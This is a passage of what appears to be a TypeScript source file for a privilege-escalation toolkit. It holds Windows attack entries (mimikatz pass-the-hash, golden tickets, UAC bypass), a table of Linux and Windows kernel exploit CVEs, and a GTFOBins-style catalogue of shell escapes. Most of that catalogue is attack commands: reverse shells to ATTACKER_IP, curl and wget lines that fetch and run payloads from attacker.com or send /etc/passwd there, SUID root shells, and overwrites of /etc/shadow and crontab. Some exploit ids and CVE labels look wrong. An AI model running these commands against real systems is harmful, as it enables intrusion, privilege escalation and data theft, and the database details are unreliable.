      "  - mimikatz: sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash>"
    ],
    remediation: "Enable Protected Users group. Use LAPS. Block SMB signing requirements. Enable Defender Credential Guard.",
    affectedVersions: ["All Windows versions with NTLM"],
    references: ["https://www.microsoft.com/security/blog/2014/07/31/new-security-defenses-against-pass-the-hash-pth-attacks/"]
  },
  {
    id: "WIN-PTK-015",
    name: "Pass-the-Ticket / Golden Ticket",
    mitreTtp: "T1558.001",
    description: "Forging Kerberos tickets (Golden/Silver) to gain unauthorized access to domain resources.",
    category: "Credential Reuse",
    severity: "critical",
    detectionCommands: [
      "klist 2>nul",
      "mimikatz # kerberos::list",
      "dsquery server -has_fsmo role:pdc 2>nul"
    ],
    exploitationSteps: [
      "Obtain KRBTGT hash (domain compromise required)",
      "Create Golden Ticket:",
      "  kerberos::golden /domain:<domain> /sid:<sid> /krbtgt:<hash> /user:<user>",
      "Inject ticket: kerberos::ptt <ticket>",
      "Access domain resources as forged user"
    ],
    remediation: "Protect domain controllers. Detect abnormal ticket lifetimes. Rotate KRBTGT password regularly.",
    affectedVersions: ["All Active Directory domains"],
    references: ["https://adsecurity.org/?p=1514"]
  },

  // UAC Bypass
  {
    id: "WIN-UAC-016",
    name: "UAC Bypass",
    mitreTtp: "T1548.002",
    description: "Bypassing User Account Control prompts to elevate privileges without user consent.",
    category: "UAC Bypass",
    severity: "high",
    detectionCommands: [
      "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA 2>nul",
      "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v ConsentPromptBehaviorAdmin 2>nul",
      "whoami /groups | findstr S-1-16-12288"
    ],
    exploitationSteps: [
      "Check UAC level (Prompt for consent = bypassable)",
      "Choose UAC bypass method:",
      "  - DLL hijacking auto-elevating programs",
      "  - Event Viewer ms-msmt: (classic)",
      "  - Disk Cleanup fodbhost.dll",
      "  - ComputerDefaults.exe edge case",
      "  - Various other signed binary abuses"
    ],
    remediation: "Set UAC to 'Always Notify'. Keep system updated. Run as standard user.",
    affectedVersions: ["Windows Vista - Windows 11"],
    references: ["https://github.com/hfiref0x/UACME"]
  },
  {
    id: "WIN-UAC-017",
    name: "UAC Whitelist Bypass",
    mitreTtp: "T1548.002",
    description: "Abusing auto-elevating signed binaries that are trusted by UAC to execute arbitrary code elevated.",
    category: "UAC Bypass",
    severity: "high",
    detectionCommands: [
      "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA 2>nul"
    ],
    exploitationSteps: [
      "Identify auto-elevating binaries (UAC whitelist)",
      "Targets: pkgmgr, CompMgmtLauncher, etc.",
      "DLL hijack or use features to spawn process",
      "Newer bypasses focus on specific binary behaviors"
    ],
    remediation: "Apply Windows updates. Monitor for suspicious child processes of auto-elevating binaries.",
    affectedVersions: ["Windows 7 - Windows 11"],
    references: ["https://github.com/Vozzie/uac-bypass"]
  },

  // Additional Windows Techniques
  {
    id: "WIN-WSC-018",
    name: "Windows Subsystem for Linux (WSL) Escape",
    mitreTtp: "T1012",
    description: "WSL instances may provide access to Windows filesystem and potential privilege escalation vectors.",
    category: "Container/VM Escape",
    severity: "medium",
    detectionCommands: [
      "wsl --list --verbose 2>nul",
      "wsl cat /etc/os-release 2>nul"
    ],
    exploitationSteps: [
      "Check if WSL is installed",
      "Access Windows filesystem from WSL: /mnt/c/",
      "May access sensitive Windows files",
      "Combine with Linux privesc techniques within WSL"
    ],
    remediation: "Restrict WSL installation. Monitor WSL activity.",
    affectedVersions: ["Windows 10 1607+"],
    references: []
  },
  {
    id: "WIN-SCHT-019",
    name: "Scheduled Task Manipulation",
    mitreTtp: "T1053.005",
    description: "Modifying scheduled tasks or creating new ones that run with elevated privileges.",
    category: "Scheduled Tasks",
    severity: "high",
    detectionCommands: [
      "schtasks /query /fo LIST /v 2>nul",
      "Get-ScheduledTask | Where-Object {$_.TaskPath -notlike '\\Microsoft\\*'}"
    ],
    exploitationSteps: [
      "Enumerate scheduled tasks",
      "Check task permissions and run context",
      "If modifiable: change action to malicious command",
      "Create new task with highest privileges if able"
    ],
    remediation: "Restrict task modification permissions. Use service accounts with minimum privileges.",
    affectedVersions: ["Windows XP+"],
    references: []
  },
  {
    id: "WIN-STARTUP-020",
    name: "Startup Folder Persistence/Escalation",
    mitreTtp: "T1547.001",
    description: "Placing executables in startup folders that execute when users log in, potentially with higher privileges.",
    category: "Startup Applications",
    severity: "medium",
    detectionCommands: [
      "dir \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\" 2>nul",
      "dir \"C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\" 2>nul"
    ],
    exploitationSteps: [
      "Check startup folder permissions",
      "Place executable in common startup folder",
      "Wait for privileged user login",
      "Or target specific user's startup folder"
    ],
    remediation: "Restrict startup folder permissions. Monitor for new files.",
    affectedVersions: ["All Windows versions"],
    references: []
  }
];

// ============================================================================
// KERNEL EXPLOIT DATABASE
// ============================================================================

const kernelExploitDatabase: KernelExploit[] = [
  // Linux Kernel Exploits
  {
    cveId: "CVE-2016-5195",
    name: "Dirty COW",
    os: "linux",
    affectedVersions: ["< 4.8.3", "< 4.7.9", "< 4.4.26-stable"],
    description: "Race condition in copy_on_write() allowing write access to read-only memory mappings. One of the most impactful local privilege escalation vulnerabilities.",
    exploitDbId: 40847,
    severity: "Critical",
    mitigation: "Update kernel to patched version (Nov 2016 patches)"
  },
  {
    cveId: "CVE-2016-5195-varient",
    name: "Dirty COW (dcow)",
    os: "linux",
    affectedVersions: ["< 4.8.3", "< 4.7.9"],
    description: "Variant of Dirty COW with improved reliability using inotify to increase race window success rate.",
    exploitDbId: 40839,
    severity: "Critical",
    mitigation: "Update kernel"
  },
  {
    cveId: "CVE-2017-1000364",
    name: "Sudo Stack Clash",
    os: "linux",
    affectedVersions: ["sudo < 1.8.20"],
    description: "Stack-based buffer overflow in sudo's getcwd_tilde() function allowing local users to gain root privileges via symbolic link manipulation.",
    exploitDbId: 42202,
    severity: "High",
    mitigation: "Update sudo to 1.8.20 or later"
  },
  {
    cveId: "CVE-2017-6074",
    name: "DCCP Double-Free",
    os: "linux",
    affectedVersions: ["< 4.10.8", "< 4.4.43"],
    description: "Double-free vulnerability in DCCP socket handling allowing local privilege escalation.",
    exploitDbId: 41458,
    severity: "High",
    mitigation: "Disable DCCP module or update kernel"
  },
  {
    cveId: "CVE-2017-1000112",
    name: "Linux Kernel UFO (Non-linear)",
    os: "linux",
    affectedVersions: ["< 4.13.5", "< 4.4.89", "< 4.9.52"],
    description: "Out-of-bounds access in packet socket handling (UFO - UDP Fragmentation Offload).",
    exploitDbId: 43334,
    severity: "High",
    mitigation: "Update kernel"
  },
  {
    cveId: "CVE-2017-16995",
    name: "netfilter nf_tables OOB",
    os: "linux",
    affectedVersions: ["< 4.14.8", "< 4.9.77", "< 4.4.112"],
    description: "Out-of-bounds read/write in netfilter subsystem allowing local privilege escalation.",
    exploitDbId: 43418,
    severity: "Critical",
    mitigation: "Update kernel"
  },
  {
    cveId: "CVE-2018-18956",
    name: "PKEXEC dbus-user-session",
    os: "linux",
    affectedVersions: ["polkit < 0.115"],
    description: "Privilege escalation via dbus-user-session and crafted environment variables.",
    exploitDbId: 45624,
    severity: "High",
    mitigation: "Update policykit"
  },
  {
    cveId: "CVE-2019-14287",
    name: "Sudo -1 UID Bypass",
    os: "linux",
    affectedVersions: ["sudo < 1.8.28"],
    description: "When run as ALL, passing -1 or 4294967295 as user ID causes sudo to interpret as 0 (root), bypassing restrictions.",
    exploitDbId: 47502,
    severity: "High",
    mitigation: "Update sudo to 1.8.28 or later"
  },
  {
    cveId: "CVE-2020-0787",
    name: "Cryptographic Services EoP",
    os: "windows",
    affectedVersions: ["Windows 10 1709+", "Windows Server 2019"],
    description: "Cryptographic Services (crypt32.dll) fails to properly handle memory, allowing local privilege escalation.",
    exploitDbId: 48142,
    severity: "Critical",
    mitigation: "KB4551432 and later cumulative updates"
  },
  {
    cveId: "CVE-2020-0668",
    name: "Windows Client Server Run-time Subsystem (CSRSS) EoP",
    os: "windows",
    affectedVersions: ["Windows 10 1903/1909"],
    description: "CSRSS fails to properly handle memory, allowing attacker to gain SYSTEM privileges.",
    exploitDbId: 48080,
    severity: "Critical",
    mitigation: "KB4541331 and later updates"
  },
  {
    cveId: "CVE-2020-0624",
    name: "Windows User Profile Service EoP",
    os: "windows",
    affectedVersions: ["Windows 10 1709+"],
    description: "User Profile Service fails to properly handle memory operations, leading to privilege escalation.",
    exploitDbId: 48078,
    severity: "High",
    mitigation: "KB4541335 and later updates"
  },
  {
    cveId: "CVE-2020-1048",
    name: "Windows Kernel Pool Corruption",
    os: "windows",
    affectedVersions: ["Windows 7 SP1+", "Windows Server 2008 R2+"],
    description: "Kernel pool corruption vulnerability allowing local privilege escalation.",
    exploitDbId: 48122,
    severity: "Critical",
    mitigation: "KB4556798 and later updates"
  },
  {
    cveId: "CVE-2021-36934",
    name: "HiveNightmare / SeriousSAM",
    os: "windows",
    affectedVersions: ["Windows 10 1809+", "Windows 11 21H2"],
    description: "Overly permissive ACLs on SAM, SYSTEM, SECURITY registry hive backup files allow reading of password hashes.",
    exploitDbId: 50270,
    severity: "High",
    mitigation: "KB5005652 - Delete volsnap.sys backups and restrict hive permissions"
  },
  {
    cveId: "CVE-2021-4034",
    name: "PwnKit (polkit pkexec)",
    os: "linux",
    affectedVersions: ["polkit/pkexec all versions from 2009-2021"],
    description: "pkexec fails to properly validate argc/argv, allowing any local user to execute code as root. Affects most Linux distributions.",
    exploitDbId: 50808,
    severity: "Critical",
    mitigation: "Update polkit to 0.105-33 or distribution-specific patched version"
  },
  {
    cveId: "CVE-2021-3156",
    name: "Baron Samedit (sudo Heap Overflow)",
    os: "linux",
    affectedVersions: ["sudo 1.8.2 - 1.8.31p2", "sudo 1.9.0 - 1.9.5p1"],
    description: "Heap-based buffer overflow in sudo's argument parsing when command ends with backslash.",
    exploitDbId: 46998,
    severity: "Critical",
    mitigation: "Update sudo to 1.9.5p2 or later"
  },
  {
    cveId: "CVE-2022-0847",
    name: "Dirty Pipe",
    os: "linux",
    affectedVersions: ["Linux 5.8 - 5.16.11/5.15.25/5.10.102"],
    description: "Vulnerability in pipe_write() allowing writing to read-only pages, including SUID binaries and /etc/passwd.",
    exploitDbId: 50908,
    severity: "Critical",
    mitigation: "Update kernel to patched version"
  },
  {
    cveId: "CVE-2022-21882",
    name: "Win32k Elevation of Privilege",
    os: "windows",
    affectedVersions: ["Windows 10 1507+", "Windows Server 2016+"],
    description: "Win32k component fails to properly handle objects in memory, allowing privilege escalation.",
    exploitDbId: 49944,
    severity: "Critical",
    mitigation: "KB5009516 and later cumulative updates"
  },
  {
    cveId: "CVE-2022-26923",
    name: "Active Directory Domain Services Elevation",
    os: "windows",
    affectedVersions: ["Windows Server 2012 R2+"],
    description: "Active Directory Certificate Services vulnerability allowing domain privilege escalation via certificate spoofing.",
    exploitDbId: 50809,
    severity: "Critical",
    mitigation: "KB5014754 - Enable Strong Certificate Binding Enforcement"
  },
  {
    cveId: "CVE-2022-37958",
    name: "Windows Network File System Elevation",
    os: "windows",
    affectedVersions: ["Windows Server 2012+"],
    description: "NFS v4.1 driver vulnerability allowing remote code execution with elevated privileges.",
    exploitDbId: null,
    severity: "Critical",
    mitigation: "KB5021235 and later updates"
  },
  {
    cveId: "CVE-2023-21768",
    name: "Windows AFD.sys Local Elevation",
    os: "windows",
    affectedVersions: ["Windows 11 22H2", "Windows Server 2022"],
    description: "Ancillary Function Driver for WinSock (AFD.sys) contains a type confusion vulnerability.",
    exploitDbId: 51438,
    severity: "High",
    mitigation: "KB5025312 and later updates"
  },
  {
    cveId: "CVE-2023-2640",
    name: "GameOverlay (Ubuntu OverlayFS)",
    os: "linux",
    affectedVersions: ["Ubuntu various kernels"],
    description: "Ubuntu-specific OverlayFS vulnerability combined with modprobe_path manipulation for LPE.",
    exploitDbId: null,
    severity: "Critical",
    mitigation: "Update Ubuntu kernel packages"
  },
  {
    cveId: "CVE-2023-32629",
    name: "GameOverlay Variant (Ubuntu)",
    os: "linux",
    affectedVersions: ["Ubuntu various kernels"],
    description: "Additional attack vector for Ubuntu OverlayFS privilege escalation.",
    exploitDbId: null,
    severity: "Critical",
    mitigation: "Update Ubuntu kernel packages"
  },
  {
    cveId: "CVE-2023-38409",
    name: "Netfilter nf_tables Use-After-Free",
    os: "linux",
    affectedVersions: ["< 6.3.11", "< 6.1.38", "< 5.15.119"],
    description: "Use-after-free vulnerability in netfilter nf_tables allowing local privilege escalation.",
    exploitDbId: 51617,
    severity: "Critical",
    mitigation: "Update kernel to patched version"
  },
  {
    cveId: "CVE-2024-1086",
    name: "nf_tables UAF (newer)",
    os: "linux",
    affectedVersions: ["Various recent kernels"],
    description: "Recent nf_tables use-after-free affecting many modern distributions.",
    exploitDbId: null,
    severity: "Critical",
    mitigation: "Update kernel to latest stable version"
  }
];

// ============================================================================
// GTFOBINS DATABASE
// ============================================================================

const gtfobinsDatabase: GTFOBinEntry[] = [
  {
    binary: "bash",
    description: "Bourne Again Shell - Common Unix shell",
    functions: [
      {
        function: "Shell",
        description: "Spawn interactive shell",
        code: "bash"
      },
      {
        function: "SUID Shell",
        description: "If SUID bit is set, run with -p to preserve privileges",
        code: "./bash -p"
      },
      {
        function: "File Read",
        description: "Read file content",
        code: "bash -c 'cat /etc/passwd'"
      },
      {
        function: "File Write",
        description: "Write to file",
        code: "bash -c 'echo data > /path/to/file'"
      },
      {
        function: "Command Execution",
        description: "Run arbitrary command",
        code: "bash -c 'command'"
      },
      {
        function: "Reverse Shell",
        description: "Connect back to attacker",
        code: "bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1"
      },
      {
        function: "Sudo Command",
        description: "If sudo allowed",
        code: "sudo -u root bash -c 'command'"
      },
      {
        function: "Bind Shell",
        description: "Listen on port",
        code: "bash -i >& /dev/tcp/0/PORT 0>&1"
      }
    ],
    suidExamples: [
      "./bash -p",
      "/usr/local/bin/bash -p"
    ],
    sudoExamples: [
      "sudo bash",
      "sudo -u user bash -c 'id'"
    ]
  },
  {
    binary: "python",
    description: "Python interpreted language",
    functions: [
      {
        function: "Shell",
        description: "Spawn Python shell then OS shell",
        code: "python -c 'import os; os.system(\"/bin/sh\")'"
      },
      {
        function: "Interactive Python",
        description: "Python REPL with os import",
        code: "python -c 'import pty; pty.spawn(\"/bin/sh\")'"
      },
      {
        function: "File Read",
        description: "Read file contents",
        code: "python -c 'print(open(\"/etc/passwd\").read())'"
      },
      {
        function: "SUID Shell",
        description: "Preserve privileges with SUID",
        code: "./python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"
      },
      {
        function: "Reverse Shell",
        description: "Python reverse shell one-liner",
        code: "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"ATTACKER_IP\",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"
      },
      {
        function: "Sudo Command",
        description: "Run as root via sudo",
        code: "sudo python -c 'import os; os.system(\"command\")'"
      },
      {
        function: "File Write",
        description: "Write data to file",
        code: "python -c 'open(\"/path/to/file\",\"w\").write(\"data\")'"
      },
      {
        function: "Base64 Encode/Decode",
        description: "Encode/decode base64",
        code: "python -c 'import base64; print(base64.b64encode(\"data\"))'"
      }
    ],
    suidExamples: [
      "./python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"
    ],
    sudoExamples: [
      "sudo python -c 'import os; os.system(\"/bin/bash\")'"
    ]
  },
  {
    binary: "perl",
    description: "Practical Extraction and Report Language",
    functions: [
      {
        function: "Shell",
        description: "Execute shell command",
        code: "perl -e 'exec \"/bin/sh\";'"
      },
      {
        function: "File Read",
        description: "Read file",
        code: "perl -e 'print open(F,\"</etc/passwd\")->getline()'"
      },
      {
        function: "File Write",
        description: "Write to file",
        code: "perl -e 'open(F,\">/path/to/file\"); print F \"data\";'"
      },
      {
        function: "Reverse Shell",
        description: "Perl reverse shell",
        code: "perl -e 'use Socket;$i=\"ATTACKER_IP\";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\")};'"
      },
      {
        function: "SUID Shell",
        description: "SUID perl preserving privs",
        code: "./perl -e 'exec \"/bin/sh\", \"-p\";'"
      },
      {
        function: "Sudo Command",
        description: "Via sudo",
        code: "sudo perl -e 'exec \"/bin/bash\";'"
      }
    ],
    suidExamples: [
      "./perl -e 'exec \"/bin/sh\", \"-p\";'"
    ],
    sudoExamples: [
      "sudo perl -e 'exec \"/bin/bash\";'"
    ]
  },
  {
    binary: "vim",
    description: "Vi IMproved text editor",
    functions: [
      {
        function: "Shell",
        description: "Spawn shell from vim",
        code: "vim -c ':! /bin/sh'"
      },
      {
        function: "Shell (vi mode)",
        description: "From within vim",
        code: ":! /bin/sh\nor\n:set shell=/bin/sh\n:shell"
      },
      {
        function: "File Read",
        description: "Read file (may bypass restrictions)",
        code: "vim /etc/passwd\n:r /etc/passwd"
      },
      {
        function: "Write File",
        description: "Write to restricted location",
        code: "vim -c ':w !sudo tee %' /etc/file"
      },
      {
        function: "SUID Shell",
        description: "If vim has SUID",
        code: "./vim -c ':! /bin/sh -p'\nor\n./vim -e -c ':!chmod u+s /bin/bash'"
      },
      {
        function: "Reverse Shell",
        description: "Reverse shell from vim",
        code: "vim -c ':! bash -i >& /dev/tcp/IP/PORT 0>&1'"
      }
    ],
    suidExamples: [
      "./vim -c ':! /bin/sh -p'",
      "./vim -e -c ':set shell=/bin/sh|shell'"
    ],
    sudoExamples: [
      "sudo vim -c ':! /bin/bash'"
    ]
  },
  {
    binary: "find",
    description: "GNU Find - search for files in directory hierarchy",
    functions: [
      {
        function: "Shell",
        description: "Execute command on found files",
        code: "find . -exec /bin/sh \\; -quit"
      },
      {
        function: "Command Execution",
        description: "Execute arbitrary command",
        code: "find / -name anything -exec whoami \\;"
      },
      {
        function: "SUID Shell",
        description: "SUID find to root shell",
        code: "./find . -exec /bin/sh -p \\; -quit"
      },
      {
        function: "File Write",
        description: "Write to file",
        code: "find / -name x -exec echo data \\> /tmp/out \\;"
      },
      {
        function: "Sudo Command",
        description: "Via sudo with exec",
        code: "sudo find / -exec /bin/bash \\;"
      }
    ],
    suidExamples: [
      "./find . -exec /bin/sh -p \\; -quit",
      "find / -exec /bin/sh -p \\;"
    ],
    sudoExamples: [
      "sudo find / -exec /bin/bash \\;",
      "sudo find . -exec bash \\;"
    ]
  },
  {
    binary: "nano",
    description: "Nano's ANOther text editor",
    functions: [
      {
        function: "Shell",
        description: "Spawn shell from nano",
        code: "nano -c '/bin/sh' # Then Ctrl+R, Ctrl+X, reset; sh 2>/dev/null"
      },
      {
        function: "Shell (extended)",
        description: "Using extended commands",
        code: "nano\nctrl+r\nctrl+x\nreset; sh 2>/dev/null"
      },
      {
        function: "File Read",
        description: "Read file",
        code: "nano /etc/passwd"
      },
      {
        function: "SUID Shell",
        description: "SUID nano",
        code: "./nano\n# ctrl+r, ctrl+x\nreset; sh -p"
      }
    ],
    suidExamples: [
      "./nano\n# Press Ctrl+R, Ctrl+X\nreset; sh -p"
    ],
    sudoExamples: [
      "sudo nano\n# Press Ctrl+R, Ctrl+X\nreset; sh"
    ]
  },
  {
    binary: "less",
    description: "File pager program",
    functions: [
      {
        function: "Shell",
        description: "Spawn shell from less",
        code: "less /etc/passwd\n! /bin/sh"
      },
      {
        function: "Shell (direct)",
        description: "Direct invocation",
        code: "less '! /bin/sh'"
      },
      {
        function: "File Read",
        description: "View file",
        code: "less /etc/shadow"
      },
      {
        function: "SUID Shell",
        description: "SUID less",
        code: "./less /etc/passwd\n! /bin/sh -p"
      },
      {
        function: "Command Execution",
        description: "Run command",
        code: "less somefile\n! whoami"
      }
    ],
    suidExamples: [
      "./less /etc/passwd\n! /bin/sh -p"
    ],
    sudoExamples: [
      "sudo less /etc/passwd\n! /bin/bash"
    ]
  },
  {
    binary: "more",
    description: "File pager (original)",
    functions: [
      {
        function: "Shell",
        description: "Spawn shell from more",
        code: "more /etc/passwd\n! /bin/sh"
      },
      {
        function: "SUID Shell",
        description: "SUID more",
        code: "./more /etc/passwd\n! /bin/sh -p"
      }
    ],
    suidExamples: [
      "./more /etc/passwd\n! /bin/sh -p"
    ],
    sudoExamples: [
      "sudo more /etc/passwd\n! /bin/bash"
    ]
  },
  {
    binary: "awk",
    description: "Pattern scanning and processing language",
    functions: [
      {
        function: "Shell",
        description: "Execute shell via awk",
        code: "awk 'BEGIN {system(\"/bin/sh\")}'"
      },
      {
        function: "Command Execution",
        description: "Run command",
        code: "awk '{system(\"whoami\")}' /etc/passwd"
      },
      {
        function: "File Read",
        description: "Read file line by line",
        code: "awk '{print}' /etc/passwd"
      },
      {
        function: "SUID Shell",
        description: "SUID awk",
        code: "./awk 'BEGIN {system(\"/bin/sh -p\")}'"
      },
      {
        function: "Sudo Command",
        description: "Via sudo",
        code: "sudo awk 'BEGIN {system(\"/bin/bash\")}'"
      }
    ],
    suidExamples: [
      "./awk 'BEGIN {system(\"/bin/sh -p\")}'"
    ],
    sudoExamples: [
      "sudo awk 'BEGIN {system(\"/bin/bash\")}'"
    ]
  },
  {
    binary: "man",
    description: "Manual page viewer",
    functions: [
      {
        function: "Shell",
        description: "Spawn shell from man",
        code: "man man\n! /bin/sh"
      },
      {
        function: "SUID Shell",
        description: "SUID man",
        code: "./man man\n! /bin/sh -p"
      }
    ],
    suidExamples: [
      "./man man\n! /bin/sh -p"
    ],
    sudoExamples: [
      "sudo man man\n! /bin/bash"
    ]
  },
  {
    binary: "cp",
    description: "Copy files and directories",
    functions: [
      {
        function: "File Copy",
        description: "Copy files",
        code: "cp /source/file /destination/"
      },
      {
        function: "Overwrite",
        description: "Overwrite files (useful with SUID)",
        code: "cp /bin/bash /tmp/bash && chmod +xs /tmp/bash"
      },
      {
        function: "SUID Abuse",
        description: "Copy SUID binary",
        code: "./cp /bin/bash /tmp/rootbash && ./cp /bin/sh /tmp/rootsh"
      }
    ],
    suidExamples: [
      "./cp /bin/bash /tmp/bash && /tmp/bash -p"
    ],
    sudoExamples: [
      "sudo cp /bin/bash /tmp/rootbash && sudo chmod +xs /tmp/rootbash"
    ]
  },
  {
    binary: "tar",
    description: "Tape ARchiver",
    functions: [
      {
        function: "File Extraction",
        description: "Extract archive",
        code: "tar xf archive.tar"
      },
      {
        function: "Path Write",
        description: "Write to arbitrary path",
        code: "tar cf /etc/shadow --checkpoint=1 --checkpoint-action=exec=sh"
      },
      {
        function: "SUID Abuse",
        description: "SUID tar for file overwrite",
        code: "./tar cf /path/to/target --checkpoint-action=exec='chmod u+s /bin/bash'"
      }
    ],
    suidExamples: [
      "./tar cf /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh -p"
    ],
    sudoExamples: [
      "sudo tar cf /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash"
    ]
  },
  {
    binary: "zip",
    description: "Package and compress files",
    functions: [
      {
        function: "Command Execution",
        description: "Execute during compression",
        code: "zip output.zip input_file -T -TT 'sh #'"
      },
      {
        function: "SUID Shell",
        description: "SUID zip",
        code: "./zip output.zip input_file -T -TT 'sh -p #'"
      }
    ],
    suidExamples: [
      "./zip out.zip /etc/passwd -T -TT '#!sh\n-sh -p'"
    ],
    sudoExamples: [
      "sudo zip out.zip /etc/passwd -T -TT '#!sh\nsh'"
    ]
  },
  {
    binary: "wget",
    description: "Network downloader",
    functions: [
      {
        function: "File Download",
        description: "Download file",
        code: "wget http://attacker.com/file -O /local/path"
      },
      {
        function: "Script Download Execute",
        description: "Download and execute",
        code: "wget http://attacker.com/shell.sh -O /tmp/s && chmod +x /tmp/s && /tmp/s"
      },
      {
        function: "Post Data",
        description: "Exfiltrate data",
        code: "wget --post-data=@/etc/passwd http://attacker.com/collect"
      },
      {
        function: "SUID Abuse",
        description: "SUID wget for overwrite",
        code: "./wget http://attacker.com/backdoor -O /usr/bin/backdoor"
      }
    ],
    suidExamples: [
      "./wget http://attacker.com/shell -O /tmp/sh && chmod +x /tmp/sh && /tmp/sh"
    ],
    sudoExamples: [
      "sudo wget http://attacker.com/shell -O /usr/local/bin/shell"
    ]
  },
  {
    binary: "curl",
    description: "Transfer data from or to server",
    functions: [
      {
        function: "File Download",
        description: "Download file",
        code: "curl http://attacker.com/file -o /local/path"
      },
      {
        function: "Script Download Execute",
        description: "Download and pipe to shell",
        code: "curl http://attacker.com/shell.sh | bash"
      },
      {
        function: "Exfiltrate",
        description: "Send data out",
        code: "curl --data @/etc/passwd http://attacker.com/collect"
      },
      {
        function: "SUID Abuse",
        description: "SUID curl",
        code: "./curl http://attacker.com/backdoor -o /tmp/bd && /tmp/bd"
      }
    ],
    suidExamples: [
      "./curl http://attacker.com/shell.sh | sh"
    ],
    sudoExamples: [
      "sudo curl http://attacker.com/shell.sh | bash"
    ]
  },
  {
    binary: "nc",
    description: "NetCat - networking utility",
    functions: [
      {
        function: "Reverse Shell",
        description: "Connect back to attacker",
        code: "nc -e /bin/sh ATTACKER_IP PORT"
      },
      {
        function: "Bind Shell",
        description: "Listen for connection",
        code: "nc -lvnp PORT -e /bin/sh"
      },
      {
        function: "Port Scan",
        description: "Scan ports",
        code: "nc -zv TARGET START_PORT-END_PORT"
      },
      {
        function: "File Transfer",
        description: "Transfer files",
        code: "nc -lvnp PORT < file_to_send"
      },
      {
        function: "SUID Shell",
        description: "SUID nc",
        code: "./nc -e /bin/sh -lp PORT"
      }
    ],
    suidExamples: [
      "./nc -e /bin/sh -lp 4444",
      "./nc ATTACKER_IP 4444 -e /bin/sh -p"
    ],
    sudoExamples: [
      "sudo nc -e /bin/bash -lp 4444"
    ]
  },
  {
    binary: "nmap",
    description: "Network exploration tool",
    functions: [
      {
        function: "Shell (interactive mode)",
        description: "Enter nmap interactive shell",
        code: "nmap\n!sh"
      },
      {
        function: "Shell (script)",
        description: "Using NSE scripts",
        code: "nmap --script=shell 127.0.0.1"
      },
      {
        function: "Command Execution",
        description: "Execute via NSE",
        code: "echo \"os.execute('/bin/sh')\" > shell.nse && nmap --script=shell.nse"
      },
      {
        function: "SUID Shell",
        description: "Older nmap versions",
        code: "./nmap\n! /bin/sh -p"
      }
    ],
    suidExamples: [
      "./nmap\n:interactive\n! /bin/sh -p"
    ],
    sudoExamples: [
      "sudo nmap\n:interactive\n! /bin/bash"
    ]
  },
  {
    binary: "git",
    description: "Distributed version control system",
    functions: [
      {
        function: "Shell",
        description: "Git shell escape",
        code: "git help config\n!/bin/sh"
      },
      {
        function: "Command Execution",
        description: "Via git hooks",
        code: "GIT_EDITOR='/bin/sh' git commit"
      },
      {
        function: "SUID Shell",
        description: "SUID git",
        code: "./git -p help config\n!/bin/sh"
      }
    ],
    suidExamples: [
      "./git -p help config\n!/bin/sh -p"
    ],
    sudoExamples: [
      "sudo git help config\n!/bin/bash"
    ]
  },
  {
    binary: "ftp",
    description: "File Transfer Protocol client",
    functions: [
      {
        function: "Shell",
        description: "FTP shell escape",
        code: "ftp\n! /bin/sh"
      },
      {
        function: "SUID Shell",
        description: "SUID ftp",
        code: "./ftp\n! /bin/sh -p"
      }
    ],
    suidExamples: [
      "./ftp\n! /bin/sh -p"
    ],
    sudoExamples: [
      "sudo ftp\n! /bin/bash"
    ]
  },
  {
    binary: "tcpdump",
    description: "Network packet dump tool",
    functions: [
      {
        function: "Command Execution",
        description: "Execute via postrotate command",
        code: "tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z /bin/sh -z ./"
      },
      {
        function: "SUID Shell",
        description: "SUID tcpdump",
        code: "./tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z ./runme -z ./"
      }
    ],
    suidExamples: [
      "./tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /bin/sh -z ./"
    ],
    sudoExamples: [
      "sudo tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z /bin/bash -z ./"
    ]
  },
  {
    binary: "chmod",
    description: "Change file modes",
    functions: [
      {
        function: "Set SUID",
        description: "Set SUID bit on binary",
        code: "./chmod u+s /bin/bash"
      },
      {
        function: "Permission Change",
        description: "Modify permissions",
        code: "./chmod 777 /etc/shadow"
      }
    ],
    suidExamples: [
      "./chmod u+s /bin/bash && /bin/bash -p"
    ],
    sudoExamples: [
      "sudo chmod u+s /bin/bash"
    ]
  },
  {
    binary: "chown",
    description: "Change file owner",
    functions: [
      {
        function: "Ownership Change",
        description: "Change file owner to root",
        code: "./chown root:root /backdoor && chmod u+s /backdoor"
      }
    ],
    suidExamples: [
      "./chown root:root /tmp/shell && ./chmod u+s /tmp/shell"
    ],
    sudoExamples: [
      "sudo chown root:root /tmp/shell && sudo chmod u+s /tmp/shell"
    ]
  },
  {
    binary: "dd",
    description: "Convert and copy a file",
    functions: [
      {
        function: "Disk/Image Operations",
        description: "Disk operations",
        code: "dd if=/dev/sda of=disk.img bs=1M"
      },
      {
        function: "File Write",
        description: "Write to file",
        code: "dd of=/etc/crontab <<< '* * * * * root /bin/bash'"
      }
    ],
    suidExamples: [
      "./dd if=/dev/zero of=/etc/crontab bs=1 count=1 conv=notrunc"
    ],
    sudoExamples: [
      "sudo dd if=/dev/zero of=/etc/shadow bs=1 count=1"
    ]
  },
  {
    binary: "base64",
    description: "Base64 encode/decode",
    functions: [
      {
        function: "Decode Execute",
        description: "Decode and execute",
